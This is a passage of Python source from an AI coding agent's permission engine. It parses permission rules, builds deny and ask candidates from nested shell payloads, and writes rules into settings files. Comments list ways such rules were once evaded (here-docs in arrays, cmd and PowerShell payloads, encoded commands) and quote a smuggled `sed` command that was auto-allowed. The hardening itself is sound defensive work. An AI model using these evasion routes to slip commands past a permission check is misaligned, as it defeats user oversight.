        # before a prefix rule on `rm` can see the `rm x` inside it.
        for sub_seg in split_bash_segments(body, opener_scan=True):
            candidates.append(_collapse_ws(sub_seg))
            sub_stripped = strip_wrappers_and_env_for_deny(sub_seg)
            if sub_stripped and sub_stripped != sub_seg:
                candidates.append(_collapse_ws(sub_stripped))
            candidates.extend(_extra_deny_candidates(sub_seg))
    for cand in candidates:
        for rule in rules:
            if rule.kind not in ("exact", "prefix", "glob"):
                continue
            if _pattern_matches_text(rule.kind, rule.value, cand):
                return rule
    return None


def _array_heredoc_bodies(command: str) -> list:
    """3.6.0.46 round three (X4): a here-document opener inside an array's `(` (`x=(cat <<EOF`): bash refuses the
    array line and runs the lines after it, so the body is read as commands too (deny and ask candidates only).
    The parens are counted on the raw text, quotes ignored: this only adds candidates."""
    out, opens = [], []
    for i, c in enumerate(command):
        if c == "(":
            opens.append(i)
        elif c == ")" and opens:
            opens.pop()
        elif c == "<" and command.startswith("<<", i) and any(command[k - 1:k] == "=" for k in opens):
            opener = _scan.heredoc_opener(command, i)
            nl = command.find("\n", opener[0]) if opener is not None else -1
            if nl != -1:
                out.append(command[nl + 1:_scan.heredoc_body_end(command, nl + 1, opener[1], opener[2])])
    return [b for b in out if b.strip()]


def _extra_deny_candidates(seg: str, _depth: int = 0) -> list:
    """2.0.10 findings 12/13: more DENY/ASK candidates for ONE segment --
    the wrapper-stripped form's basename (`sudo /usr/bin/git push`), each
    form with the tool's global options dropped (`git -C x push` ->
    `git push`), and the command text a wrapper carries as a payload
    (`flock f -c 'rm x'`, `find . -exec rm {} ;`). Only ever adds."""
    stripped = strip_wrappers_and_env_for_deny(seg)
    forms = [_collapse_ws(seg), _collapse_ws(stripped)]
    for base in _basename_forms(stripped):
        forms.append(_collapse_ws(base))
    for form in list(forms):
        no_opts = _ps.strip_tool_global_options(form)
        if no_opts:
            forms.append(_collapse_ws(no_opts))
    if _depth < 3:
        for payload in _segment_payloads(seg):
            subs, groups = _scan.span_bodies(payload)
            for part in [payload] + subs + groups:
                for sub in split_bash_segments(part, opener_scan=True) or [part]:
                    forms.extend(_extra_deny_candidates(sub, _depth + 1))
        cmd_texts, ps_texts = _other_shell_payloads(stripped)  # 3.6.0.48 (A3, O243)
        for text in cmd_texts:
            for sub in split_bash_segments(text, opener_scan=True) or [text]:
                forms.extend(_extra_deny_candidates(sub, _depth + 1))
        for text in ps_texts:
            for cand in dict.fromkeys(ps_candidates(text)):
                forms.extend(_extra_deny_candidates(cand, _depth + 1))
    return [f for f in forms if f]


def _other_shell_payloads(seg: str) -> "tuple[list, list]":
    """3.6.0.48 (A3, O243): (the texts a Bash segment hands to cmd.exe, the texts it hands to PowerShell): the body
    of `cmd /c|/k|/r ...` (Git Bash's `cmd //c ...` too) with its cmd pieces, and the `-Command`/`-c` string of
    `powershell`/`pwsh`, as the PowerShell side reads them (perm_ps.payloads). Deny and ask candidates only."""
    tokens = _deny_tokens(seg)
    head = tokens[0].replace("\\", "/").rsplit("/", 1)[-1].lower() if tokens else ""
    if head in _pa._CMD:
        # 3.6.0.48 (FIX2-A): `/c` glued to its text (`cmd /cpython`) is cmd's switch too
        text = re.sub(r"(?<=\s)//?([ckrCKR])(?=[^\s:])", r"/\1 ", seg.strip(), count=1)
        texts = _pa.payloads(re.sub(r"(?<=\s)//([ckrCKR])(?=\s|$)", r"/\1", text))
        return list(dict.fromkeys(texts + [_cmd_as_read(t) for t in texts])), []
    if head in _pa._NESTED:
        return [], list(dict.fromkeys(_pa.payloads(seg.strip()) + _ps_command_texts(seg)))
    return [], []


def _other_shell_opaque(seg: str, _depth: int = 0) -> bool:
    """3.6.0.48 review (bash-rules#9): a Bash segment that hands PowerShell text it runs as a string the rules cannot
    read, as the PowerShell tool's own test reads it (perm_ps.is_opaque: `iex` / `Invoke-Expression`, a constant
    call it cannot work out, `-EncodedCommand`, `-File`), also through `cmd /c`."""
    cmd_texts, ps_texts = _other_shell_payloads(seg)
    if ps_texts:
        return any(_pa.is_opaque(c) for t in ps_texts for c in ps_candidates(t))
    toks = _pa._tokens(seg)
    if toks and _pa._unquote(toks[0]).replace("\\", "/").rsplit("/", 1)[-1].lower() in _pa._NESTED:
        return _pa.is_opaque(seg)  # no command text: `-EncodedCommand`, `-File`
    return _depth < 3 and any(_other_shell_opaque(p, _depth + 1) for t in cmd_texts for p in split_bash_segments(t))


def _cmd_as_read(text: str) -> str:
    """3.6.0.48 (FIX2-A, O243): a piece of a `cmd /c` string as cmd reads it: `^` (its escape) off, `\\` a folder
    separator (`C:\\x\\python.exe` names python), a leading `@` (echo off) and cmd's own `call` off."""
    text = re.sub(r"\^(.)", r"\1", text).replace("\\", "/").strip()
    for _ in range(4):
        text = text.lstrip("@").strip()
        m = re.match(r"(?i)call\s+", text)
        if m is None:
            break
        text = text[m.end():]
    return text


# 3.6.0.48 (FIX2-A, O243): powershell's / pwsh's switches that take a value (any unique prefix is accepted)
_PS_VALUE_SWITCHES = ("executionpolicy", "ep", "windowstyle", "version", "psconsolefile", "inputformat",
                      "outputformat", "of", "configurationname", "configurationfile", "workingdirectory", "wd",
                      "settingsfile", "custompipename", "encodedarguments", "ea")


def _ps_command_texts(seg: str) -> list:
    """3.6.0.48 (FIX2-A, O243): the command text powershell / pwsh runs, as it reads its own switches: `-Command` by
    any unique prefix (`-Com`), with `/` for `-` (Git Bash's `//c` reaches it as `/c`), and the words after the
    switches when no switch names them (Windows PowerShell's default is -Command). [] for -File and
    -EncodedCommand (the caller's opaque test reads them)."""
    toks = _pa._tokens(_pa.clean_head(seg))
    i = 1
    while i < len(toks):
        t = toks[i]
        name = re.sub(r"^(?://?|--?)", "", t).lower() if re.match(r"^(?://?|--?)[A-Za-z]", t) else ""
        if not name:
            return [_pa._unquote(" ".join(toks[i:]))] if i < len(toks) else []
        name = name.split(":", 1)[0]
        if name in ("c", "cmd", "command") or (len(name) >= 3 and "command".startswith(name)):
            return [_pa._unquote(" ".join(toks[i + 1:]))] if i + 1 < len(toks) else []
        if name in ("f", "file", "e", "ec", "enc") or "encodedcommand".startswith(name) and len(name) >= 2 \
                or (len(name) >= 2 and "file".startswith(name)):
            return []
        if ":" not in t and any(v.startswith(name) for v in _PS_VALUE_SWITCHES):
            i += 2
            continue
        i += 1
    return []


# =============================================================================
# 4. Rule + parse_rule -- the grammar itself.
# =============================================================================

_PATH_TOOLS = frozenset({"Read", "Edit", "Write", "Glob", "Grep", "NotebookEdit"})
# [bin sec.5]: content that LOOKS like a Windows path gets only the paren
# unescape and KEEPS its backslashes -- gated to path-kind tools only (a
# Bash/PowerShell command is never subject to this exception; see the
# module docstring's own reasoning in the H2 report for why).
_WIN_PATH_EXCEPTION_RE = re.compile(r"^(?:[A-Za-z]:\\|~\\|\\(?![()!#]))")


@dataclass
class Rule:
    tool: str
    kind: str  # bare|exact|prefix|glob|path|domain|mcp_server|mcp_server_all|mcp_tool|tool_glob|agent|skill|skill_prefix|param|invalid
    value: Optional[str] = None
    negated: bool = False
    param_key: Optional[str] = None
    param_value: Optional[str] = None
    source: str = ""
    base_dir: Optional[Path] = None
    raw: str = ""
    error: Optional[str] = None


def _unescape_content(content_raw: str, *, path_exception_eligible: bool) -> str:
    """`\\(`->`(`, `\\)`->`)`, then `\\\\`->`\\` [bin sec.5] -- skipped for
    a Windows-path-shaped path-rule content, which keeps its backslashes."""
    if path_exception_eligible and _WIN_PATH_EXCEPTION_RE.match(content_raw):
        return content_raw.replace("\\(", "(").replace("\\)", ")")
    return content_raw.replace("\\(", "(").replace("\\)", ")").replace("\\\\", "\\")


def _parse_mcp_rule(raw: str, *, source: str, action: Optional[str]) -> Optional[Rule]:
    """`mcp__server`, `mcp__server__*`, `mcp__server__tool` -- bare, NO
    parens (a parenthesised MCP rule is invalid) [bin sec.5]. Allow rules
    permit a glob only in the TOOL position after a literal
    `mcp__<server>__` prefix; deny/ask accept wildcards anywhere."""
    if not raw.startswith("mcp__"):
        return None
    if "(" in raw or ")" in raw:
        return Rule(tool=raw, kind="invalid", raw=raw, source=source,
                    error="MCP rules do not support patterns in parentheses")
    rest = raw[len("mcp__"):]
    if rest.endswith("__*"):
        server = rest[:-3]
        if action == "allow" and "*" in server:
            return Rule(tool=raw, kind="invalid", raw=raw, source=source,
                        error="allow rules permit globs only in the tool position")
        return Rule(tool=server, kind="mcp_server_all", value="*", raw=raw, source=source)
    if "__" in rest:
        # finding 13: split on the FIRST "__" (matches manager.
        # split_mcp_tool_name's own convention) -- `rsplit` (the LAST
        # "__") mis-parses a rule naming a tool whose OWN name contains a
        # literal "__" (e.g. mcp__srv__list__files -> server="srv__list"
        # instead of "srv"), so it can never match that tool.
        server, tool_part = rest.split("__", 1)
        if action == "allow" and "*" in server:
            return Rule(tool=raw, kind="invalid", raw=raw, source=source,
                        error="allow rules permit globs only in the tool position")
        return Rule(tool=server, kind="mcp_tool", value=tool_part, raw=raw, source=source)
    return Rule(tool=rest, kind="mcp_server", value=None, raw=raw, source=source)


_PARAM_RULE_RE = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*):(.*)$")


def parse_rule(raw: str, *, source: str = "", base_dir: Optional[Path] = None,
                action: Optional[str] = None) -> Rule:
    """Parse ONE permission rule string [bin sec.5]. `Tool(content)`: first
    `(` and the LAST `)` (which must be the final char); no parens -> bare
    (the whole tool, or -- with an unescaped `*` -- a tool-name glob,
    deny/ask only); `Bash()` (empty content) == bare. `action`
    ("deny"|"ask"|"allow"|None) only affects MCP/tool-glob/param-rule
    validation (some shapes are deny/ask only)."""
    raw = raw.strip()
    mcp = _parse_mcp_rule(raw, source=source, action=action)
    if mcp is not None:
        return mcp

    idx = raw.find("(")
    if idx == -1:
        if "*" in raw:
            if action == "allow":
                return Rule(tool=raw, kind="invalid", raw=raw, source=source,
                            error="a bare tool-name glob is deny/ask only")
            return Rule(tool=raw, kind="tool_glob", raw=raw, source=source)
        # review item 92: `Task` is the historical name of `Agent` -- a rule
        # spelled either way governs the one tool (calls are canonicalised
        # to `Agent` in PermissionEngine._decide).
        return Rule(tool="Agent" if raw == "Task" else raw, kind="bare", raw=raw, source=source)

    tool = raw[:idx]
    if tool == "Task":
        tool = "Agent"
    if not raw.endswith(")") or "(" in tool or ")" in tool:
        return Rule(tool=tool, kind="invalid", raw=raw, source=source, error="malformed rule")
    content_raw = raw[idx + 1:-1]
    if content_raw == "":
        return Rule(tool=tool, kind="bare", raw=raw, source=source)  # Bash() == whole tool

    is_path_tool = tool in _PATH_TOOLS
    content = _unescape_content(content_raw, path_exception_eligible=is_path_tool)

    if tool in ("Bash", "PowerShell"):
        classified = classify_pattern_content(content)
        if classified["kind"] == "invalid":
            return Rule(tool=tool, kind="invalid", raw=raw, source=source, error=classified["error"])
        return Rule(tool=tool, kind=classified["kind"], value=classified["value"], raw=raw, source=source, base_dir=base_dir)

    if is_path_tool:
        negated = content.startswith("!")
        value = _ps.msys_rule_value(content[1:] if negated else content)  # 3.6.0.46 perms:P4 (r2): `//c/x` is C:
        return Rule(tool=tool, kind="path", value=value, negated=negated, raw=raw, source=source, base_dir=base_dir)

    if tool in ("WebFetch", "Browser"):  # 3.6.0.6 W: Browser(domain:...) works as WebFetch(domain:...) does
        if not content.startswith("domain:"):
            return Rule(tool=tool, kind="invalid", raw=raw, source=source, error=f"{tool} rules must use domain:")
        return Rule(tool=tool, kind="domain", value=content, raw=raw, source=source)

    if tool == "Agent":
        return Rule(tool=tool, kind="agent", value=content, raw=raw, source=source)

    if tool == "Skill":
        if content.endswith(" *"):
            return Rule(tool=tool, kind="skill_prefix", value=content[:-2], raw=raw, source=source)
        return Rule(tool=tool, kind="skill", value=content, raw=raw, source=source)

    m = _PARAM_RULE_RE.match(content)
    if m:
        if action == "allow":
            return Rule(tool=tool, kind="invalid", raw=raw, source=source, error="Tool(param:value) rules are deny/ask only")
        return Rule(tool=tool, kind="param", param_key=m.group(1), param_value=m.group(2), raw=raw, source=source)

    classified = classify_pattern_content(content)
    if classified["kind"] == "invalid":
        return Rule(tool=tool, kind="invalid", raw=raw, source=source, error=classified["error"])
    return Rule(tool=tool, kind=classified["kind"], value=classified["value"], raw=raw, source=source, base_dir=base_dir)


# =============================================================================
# 5. PermissionEngine -- decide(), the mode table, suggested_rules,
#    add_allow_rule, bare-name catalog removal.
# =============================================================================

@dataclass
class Decision:
    action: str  # "allow" | "deny" | "ask"
    reason: str
    source: str = ""
    suggested_rule: Optional[str] = None
    matched_rule: Optional[Rule] = None
    # U2: an INTERACTIVE answer may carry a rule the session should now
    # honour (`allow_session`/`allow_always`) and free-text feedback from a
    # denial ("tell Claude what to do differently"). Both are ignored by
    # every non-interactive caller.
    rule: Optional[str] = None
    message: str = ""
    # print-mode only: {"tool_name","tool_input","reason"} -- what
    # headless.py/output.py surface as `permission_denials` in the json
    # result (D6: an `ask` outcome in print mode -> deny + this).
    permission_denial: Optional[dict] = None
    # 3.6.0.32 R: True only for an ask the mode table made (no rule matched: the agent's own careful mode asked), so
    # crew/run_consent.py can tell it from an explicit ask rule; every other decision leaves it False.
    mode_ask: bool = False
    # 3.6.0.48 Q12: the mode-table row of a mode's ask ("read_outside" for a read outside the working folders, which
    # crew/run_consent.lift lifts like any other ask a mode makes for a command); "" for every other decision.
    category: str = ""


def _str_field(tool_input, key: str) -> str:
    """review item 21: a tool_input field as a string -- "" when it is
    missing, null, a list, a number... (the tool itself reports the bad
    argument; the permission check must not crash on it)."""
    value = tool_input.get(key) if isinstance(tool_input, dict) else None
    return value if isinstance(value, str) else ""


def _escape_rule_content(text: str) -> str:
    """`\\`->`\\\\` FIRST, then `(`->`\\(`, `)`->`\\)` -- the inverse of
    `parse_rule`'s own unescape, used by both `add_allow_rule` and
    `PermissionEngine.suggest_rule`."""
    text = text.replace("\\", "\\\\")
    return text.replace("(", "\\(").replace(")", "\\)")


def build_rule_text(tool: str, content: str) -> str:
    return f"{tool}({_escape_rule_content(content)})"


# vibes/review.md finding 6: `sed` dropped entirely -- its `e` command
# runs a shell command (`sed -n "1e touch /tmp/pwn" f` was auto-allowed in
# acceptEdits), and no flag-level allowlist can prove a sed script inert.
_EDIT_LIKE_BASH_CMDS = frozenset({"mkdir", "touch", "rm", "rmdir", "mv", "cp"})
_MULTI_WORD_VERBS = frozenset({"git", "npm", "npx", "pnpm", "yarn", "uv", "pip", "python",
                                "cargo", "go", "make", "docker", "gh", "kubectl", "dotnet"})


def _applicable_path_rule_source_tools(calling_tool_name: str, action: str) -> set:
    """Which rule.tool VALUES are consulted when deciding a call to
    `calling_tool_name` [D-CFG]: Read-deny blocks Edit/Write; Edit rules
    cover Write/NotebookEdit; Write(...)/Glob(...) are NEVER consulted (not
    even for a Write call -- only Edit-kind rules cover it); Glob/Grep
    consult Read deny/ask/allow rules against their own `path` argument
    (finding 6: Claude Code applies Read rules to Glob/Grep best-effort --
    a `Read(.env)` deny must also block `Grep(path=".env")`)."""
    if calling_tool_name == "Read":
        return {"Read"}
    if calling_tool_name in ("Edit", "NotebookEdit"):
        return {"Edit", "Read"} if action == "deny" else {"Edit"}
    if calling_tool_name == "Write":
        return {"Edit", "Read"} if action == "deny" else {"Edit"}
    if calling_tool_name in ("Glob", "Grep"):
        return {"Read"}
    return set()


def _in_git_folder(target: Path) -> bool:
    """3.6.0.46 perms:P5: `target` is a repository's `.git` (folder or file) or lies under one, as written or as
    the file system resolves it (a link, a Windows short name, `.git.`); case is ignored."""
    paths = [target]
    try:
        paths.append(target.resolve())
    except (OSError, ValueError, RuntimeError):
        pass
    return any(part.rstrip(". ").lower() == ".git" if os.name == "nt" else part.lower() == ".git"
               for p in paths for part in p.parts)


def _is_git_segment(seg: str, names=("git",)) -> bool:
    """3.6.0.46 perms:P5: the segment's command (wrappers and env words off) is git (or one of `names`)."""
    tokens = _deny_tokens(seg)
    head = tokens[0].replace("\\", "/").rsplit("/", 1)[-1].lower() if tokens else ""
    return _EXE_EXT_RE.sub("", head) in names


def _bash_command_all_segments_readonly(command: str) -> bool:
    # review item 1: a command on a heredoc's opener line is a segment of
    # its own here too (the mode table and the plan-mode ban use this).
    segments = split_bash_segments(command, opener_scan=True)
    return bool(segments) and all(is_read_only_bash_segment(s) for s in segments)


# Halo 3.2.2.0 R4: tools that only read -- allowed in every mode's row, plan
# mode included. Read/Glob/Grep keep their own path-aware categories above
# (read_in_workdir / read_outside); an MCP tool joins when its server marks
# it `readOnlyHint` (tools/mcp_tool.py's `is_read_only`).
READ_TOOL_NAMES = frozenset({
    "LS", "BashOutput", "ToolSearch", "Skill", "knowledge_search", "recall",
    "ListMcpResourcesTool", "ReadMcpResourceTool", "TaskList",
})
# 3.6.0.0 R16: the tools that hand work to sub-agents. Never mode-table-gated in any mode or entry point (print mode,
# the TUI, Studio, a sub-agent, headless): what each sub-agent then does is decided by its own engine, and depth-1 plus
# the concurrency cap (agent/subagent.py) are the guardrails. An explicit deny/ask rule still governs each one.
DELEGATE_TOOL_NAMES = frozenset({"Agent", "Task", "Workflow"})
# Tools with no side effect a mode needs to gate: the session's own plan, board, claims and notes, a status line to the
# person, the tool catalog. Allowed in every mode (an explicit deny/ask rule, checked first, still overrides).
# (3.0.3.0: the Orchestra's claim tools write only the run's own claims/events logs; 3.6.0.0 R16: the shared task
# board -- TaskCreate/TaskUpdate, the session's own tasks.json -- and SendUserMessage join; they only plan or speak.)
UNGATED_TOOL_NAMES = frozenset({
    "TodoWrite", "ToolSearch", "OrchestraClaim", "OrchestraRelease", "OrchestraClaims", "OrchestraNote",
    "knowledge_add", "knowledge_search", "TaskCreate", "TaskUpdate", "SendUserMessage",
})
# The web reads: allowed in plan mode (research needs the web); every other
# mode keeps what it decided before (default/acceptEdits ask, dontAsk refuses).
WEB_READ_TOOL_NAMES = frozenset({"WebFetch", "WebSearch"})
# 3.6.0.6 W: the Browser tool's actions decided as WebFetch is for the same address (the rest as a change)
BROWSER_READS = frozenset({"open", "read", "screenshot", "close"})


def browser_address(tool_input: dict, tool) -> str:
    """The address a Browser call acts on: its `url` for open, else the page the session's browser has open."""
    if _str_field(tool_input, "action") == "open":
        return _str_field(tool_input, "url")
    try:
        from halo_harness.tools.browser import last_address
        return (tool.page_url() if tool is not None and hasattr(tool, "page_url") else "") or last_address()
    except Exception:
        return ""


def browser_address_kind(address: str, *, windows: Optional[bool] = None) -> "tuple[str, Optional[str]]":
    """3.6.0.46 listeners:LF-1: ("web", None) for an http(s) address, about:blank, no address, or one with no scheme
    (opened as https); ("file", <local path>) for a `file:` address (also behind `view-source:`); ("other", None) for
    any other scheme (javascript:, data:, chrome:, ...). On Windows (r2) the path is percent-decoded before its
    drive is read (`file:///C%3A/x` is `C:\\x`), and ("file", None) is an address Halo cannot read as ONE local
    path: a host other than localhost, a percent-encoded `/` or `\\`, or more slashes than `file:///`."""
    s = (address or "").strip()
    if s[:12].lower() == "view-source:":
        s = s[12:].strip()
    m = re.match(r"^([a-zA-Z][a-zA-Z0-9+.-]*):", s)  # browser_cdp.open's own test for a scheme
    scheme = m.group(1).lower() if m else ""
    if not m or ((scheme == "localhost" or "." in scheme) and re.match(r"^[^:]+:\d+(?:/|$)", s)):
        return "web", None  # `localhost:3000`, `example.com:8080`: a host and a port, as on the tag
    if scheme in ("http", "https") or re.split(r"[?#]", s, maxsplit=1)[0].lower() == "about:blank":
        return "web", None  # r2 R1: `about:blank#x` and `about:blank?x` are about:blank
    if scheme != "file":
        return "other", None
    from urllib.parse import urlsplit
    from urllib.request import url2pathname
    parts = urlsplit(s.replace("\\", "/"))
    host = (parts.netloc or "").lower()
    # 3.6.0.46 LF-1 (the breaker's round): a browser's (WHATWG) parser roots a path with no `/` after `file:`
    # (`file:etc/passwd` is file:///etc/passwd); on Linux and macOS a host names no other machine and extra
    # leading slashes are one
    upath = parts.path if parts.path.startswith("/") else "/" + parts.path
    if not (os.name == "nt" if windows is None else windows):
        return "file", url2pathname("/" + upath.lstrip("/"))
    from urllib.parse import unquote
    # 3.6.0.46 LF-1 (r2): a browser decodes the path before it reads the drive; what it cannot read as one local
    # path (another host, an encoded separator, a network path) is a read Halo cannot place
    if host not in ("", "localhost") or re.search(r"%(?:2[fF]|5[cC])", upath):
        return "file", None
    path = unquote(upath)
    drive = re.match(r"^/([A-Za-z])[:|](?:/(.*))?$", path)
    if drive:
        return "file", f"{drive.group(1).upper()}:\\" + (drive.group(2) or "").replace("/", "\\")
    if path.startswith("//"):
        return "file", None
    if re.match(r"^/[A-Za-z]\$(?:/|$)", path):  # 3.6.0.48 (L960b): `/c$/x` is the share C:\x or a folder `c$`: unplaced
        return "file", None
    return "file", path.replace("/", "\\")


def plan_mode_refusal(what: str) -> str:
    """The text a write gets in plan mode: what the call does and the way out."""
    return (f"plan mode: {what} writes; research with the read tools and the web, then call "
            f"ExitPlanMode with the plan (Shift+Tab or /plan off leaves plan mode)")


# 3.6.0.51: the path fields of the file tools, which decide() reads in Git Bash's spelling on Windows.
_FILE_PATH_KEYS = {"Read": ("file_path",), "Edit": ("file_path",), "Write": ("file_path",),
                   "NotebookEdit": ("notebook_path", "file_path"), "Glob": ("path",), "Grep": ("path",)}


def git_bash_paths(tool_name, ti) -> None:
    """3.6.0.51: on Windows a file tool's path fields in Git Bash's spelling (`/c/x/f.py`; Glob's absolute pattern
    too) are read as Git Bash reads them, IN PLACE (`ti` is the call's own input). Whoever judges the call (an
    armed pack's policy first, agent/policy_gate.py; then the rules here; then a hook) and the tool that runs it
    see ONE spelling, the real file's. Elsewhere, and for any other tool or value, nothing changes."""
    if not isinstance(ti, dict) or tool_name not in _FILE_PATH_KEYS:
        return
    for key in _FILE_PATH_KEYS[tool_name]:
        if _ps.windows_drive_path(ti.get(key)) != ti.get(key):
            ti[key] = _ps.windows_drive_path(ti[key])
    if tool_name == "Glob" and _ps.windows_drive_glob(ti.get("pattern")) != ti.get("pattern"):
        ti["pattern"] = _ps.windows_drive_glob(ti["pattern"])

_MODE_TABLE = {
    "read_in_workdir":       {"default": "allow", "acceptEdits": "allow", "plan": "allow", "dontAsk": "allow"},
    "read_tool":             {"default": "allow", "acceptEdits": "allow", "plan": "allow", "dontAsk": "allow"},
    "web_read":              {"default": "ask", "acceptEdits": "ask", "plan": "allow", "dontAsk": "deny"},
    "read_outside":          {"default": "ask", "acceptEdits": "ask", "plan": "ask", "dontAsk": "deny"},
    "readonly_bash":         {"default": "allow", "acceptEdits": "allow", "plan": "allow", "dontAsk": "allow"},
    "edit_write_in_workdir": {"default": "ask", "acceptEdits": "allow", "plan": "deny", "dontAsk": "deny"},
    "other":                 {"default": "ask", "acceptEdits": "ask", "plan": "deny", "dontAsk": "deny"},
    # H6 scope C: only ever produced by _categorize when self.mode=="plan"
    # AND the target IS self.plan_file -- filled in for every mode
    # defensively (never actually reached outside "plan") rather than
    # falling back to _MODE_TABLE["other"]'s deny.
    "plan_file_write":       {"default": "allow", "acceptEdits": "allow", "plan": "allow", "dontAsk": "allow"},
}


def _agent_rule(rules: list) -> "Optional[Rule]":
    """3.6.0.0 R16: the first rule written for Agent / Task, bare (`Agent`) or typed (`Agent(general-purpose)`). A
    workflow spawns sub-agents of types the call cannot name up front (every spawn goes through run_agent_call
    without a second decision), so a deny or ask for any of them holds the whole Workflow call back, naming the rule."""
    for r in rules:
        if r.tool in ("Agent", "Task") and r.kind != "invalid":
            return r
    return None


def bare_deny_tool_names(deny_rules: list) -> set:
    """Bare tool names (kind == "bare") among DENY rules / --disallowedTools
    -- these remove the tool from the session's catalog entirely, for the
    whole session, rather than being consulted per call [D-CFG].

    vibes/review.md finding 8: an `Agent` bare-deny also removes `Task`
    (its registered alias -- the same tool under the other name; the
    alias used to survive the removal entirely)."""
    names = {r.tool for r in deny_rules if r.kind == "bare"}
    if "Agent" in names or "Task" in names:  # review item 92: both directions
        names |= {"Agent", "Task", "Workflow"}  # 3.6.0.0 R16: no sub-agents means none through a workflow either
    return names


def _mcp_server_matches(pattern: str, server: str) -> bool:
    """`pattern` is a `Rule.tool` server name, possibly containing an
    unescaped `*` (only ever possible for a DENY/ASK rule -- `_parse_mcp_rule`
    already rejects a glob in the server position for `action="allow"`)."""
    if "*" in pattern:
        return fnmatch.fnmatchcase(server, pattern)
    return server == pattern


def _mcp_tool_part_matches(pattern: str, tool_part: str) -> bool:
    if "*" in pattern:
        return fnmatch.fnmatchcase(tool_part, pattern)
    return tool_part == pattern


def mcp_deny_tool_names(deny_rules: list, candidate_names) -> set:
    """H3 must-do: which `mcp__...` names among `candidate_names` (the
    live/registered catalog) a DENY rule removes from the session's
    FROZEN catalog, exactly like a bare-tool-name deny does for a
    built-in tool [D-CFG]. Two rule kinds apply here: a server-scoped one
    (`mcp__server` / `mcp__server__*`, kind mcp_server/mcp_server_all)
    removes every tool of that server; a single-tool one (`mcp__server__
    tool`, kind mcp_tool -- finding 13's own required outcome: "mcp__srv
    __tool deny rules remove the tool") removes just that ONE name. Both
    are glob-aware (finding 15: `mcp__*`/`mcp__gith*` remove every/
    matching server's tools; `mcp__srv__list_*` removes matching tools of
    one server) and split the candidate name on the FIRST `__` after
    `mcp__` (finding 13: matches `manager.split_mcp_tool_name`'s own
    convention -- a `rsplit` here would mis-parse a candidate tool name
    that itself contains `__`)."""
    server_rules = [r for r in deny_rules if r.kind in ("mcp_server", "mcp_server_all")]
    tool_rules = [r for r in deny_rules if r.kind == "mcp_tool"]
    if not server_rules and not tool_rules:
        return set()
    removed = set()
    for name in candidate_names:
        if not name.startswith("mcp__"):
            continue
        rest = name[len("mcp__"):]
        server, _, tool_part = rest.partition("__")
        if any(_mcp_server_matches(r.tool, server) for r in server_rules):
            removed.add(name)
            continue
        if any(_mcp_server_matches(r.tool, server) and _mcp_tool_part_matches(r.value or "", tool_part)
               for r in tool_rules):
            removed.add(name)
    return removed


class SettingsWriteRefused(Exception):
    """Raised by `add_allow_rule` instead of silently clobbering an
    existing settings file that doesn't parse (finding 13) -- a one-line
    trailing comma in `settings.local.json` must never lose the rest of
    that file's content (its `env` block, other permission rules, ...)."""


def _detect_json_indent(text: str) -> "int | str":
    """2.0.1 hygiene: the existing file's own indent width, read from its
    first indented line -- `add_allow_rule` used to always re-serialise
    with a hardcoded `indent=2`, silently reflowing a file written with a
    different width (a hand-edited 4-space file, or anything else Claude
    Code or an editor produced) even though the only LOGICAL change is one
    new array entry (seen live: a fixture settings.json's indentation
    changed even though every value stayed the same). Key order itself was
    already preserved (Python's `dict`/`json.loads` keep source order, and
    `add_allow_rule` only ever mutates/appends in place) -- this fixes the
    other half, indentation. Tabs are preserved as `"\\t"` (json.dumps
    accepts a string `indent` too); a file with no indented line at all
    (compact/single-line JSON, or one that doesn't exist yet) falls back to
    2, this harness's own existing default."""
    for line in text.splitlines():
        if line[:1] in (" ", "\t"):
            stripped = line.lstrip(" \t")
            if not stripped:
                continue
            indent_chars = line[: len(line) - len(stripped)]
            return "\t" if "\t" in indent_chars else len(indent_chars)
    return 2


def add_allow_rule(rule_text: str, destination: str, *, cwd: Path) -> Path:
    """Write `rule_text` into `<dest>/settings[.local].json`'s
    `permissions.allow` list, tmp + `os.replace` (D-CFG). `destination` is
    "local" | "project" | "user"; "session" is in-memory only and must be
    handled by the CALLER (nothing to write to disk). Raises
    `SettingsWriteRefused` (finding 13) rather than overwriting an
    EXISTING file that fails to parse as a JSON object -- never silently
    replace it with `{"permissions": {"allow": [rule]}}`."""
    return _add_rule(rule_text, destination, cwd=cwd, key="allow", who="add_allow_rule")


def add_ask_rule(rule_text: str, destination: str, *, cwd: Path) -> Path:
    """3.6.0.37 P14 (the card's "Yes, but always ask"): the same as `add_allow_rule` -- the same files, the same
    refusals -- into `permissions.ask`; never touches `permissions.allow`."""
    return _add_rule(rule_text, destination, cwd=cwd, key="ask", who="add_ask_rule")


def _add_rule(rule_text: str, destination: str, *, cwd: Path, key: str, who: str) -> Path:
    if destination == "local":
        path = Path(cwd) / ".claude" / "settings.local.json"
    elif destination == "project":
        path = Path(cwd) / ".claude" / "settings.json"
    elif destination == "user":
        from halo_harness.config.paths import claude_config_dir
        path = claude_config_dir() / "settings.json"
    else:
        raise ValueError(f"{who}: unsupported destination {destination!r} (use 'session' in-memory instead)")

    data: dict = {}
    indent: "int | str" = 2
    if path.exists():
        try:
            text = path.read_text(encoding="utf-8-sig")
        except OSError as e:
            raise SettingsWriteRefused(f"could not read existing settings file {path}: {e}") from e
        try:
            data = json.loads(text)
        except ValueError as e:
            raise SettingsWriteRefused(
                f"{path} does not parse as JSON ({e}) -- refusing to overwrite it; fix the file by hand first"
            ) from e
        if not isinstance(data, dict):
            raise SettingsWriteRefused(f"{path} does not contain a JSON object at its root -- refusing to overwrite it")
        # 2.0.1 hygiene: the file's OWN indent width, never this harness's
        # hardcoded 2-space default -- see _detect_json_indent's docstring.
        indent = _detect_json_indent(text)

    path.parent.mkdir(parents=True, exist_ok=True)
    perms = data.get("permissions")
    if not isinstance(perms, dict):
        perms = {}
        data["permissions"] = perms
    rule_list = perms.get(key)
    if not isinstance(rule_list, list):
        rule_list = []
        perms[key] = rule_list
    if rule_text not in rule_list:
        rule_list.append(rule_text)

    # finding 20: private temp file, then the OLD file's mode (a 0600
    # `~/.claude/settings.json` holding an `env` token stays 0600).
    from halo_harness.privateio import write_atomic_keep_mode
    write_atomic_keep_mode(path, json.dumps(data, indent=indent) + "\n",
                           new_file_mode=0o600 if destination == "user" else 0o644)
    return path


class PermissionEngine:
    """`decide(tool_name, tool_input, tool) -> Decision`. `deny_rules`/
    `ask_rules`/`allow_rules` are flat, ALREADY-precedence-assembled lists
    (the caller -- agent/loop.py / cli.py -- is responsible for gathering
    them from Settings + `--allowedTools`/`--disallowedTools` +
    `projects[cwd].allowedTools` + session rules, dropping untrusted
    project/local ALLOW entries before ever constructing this engine;
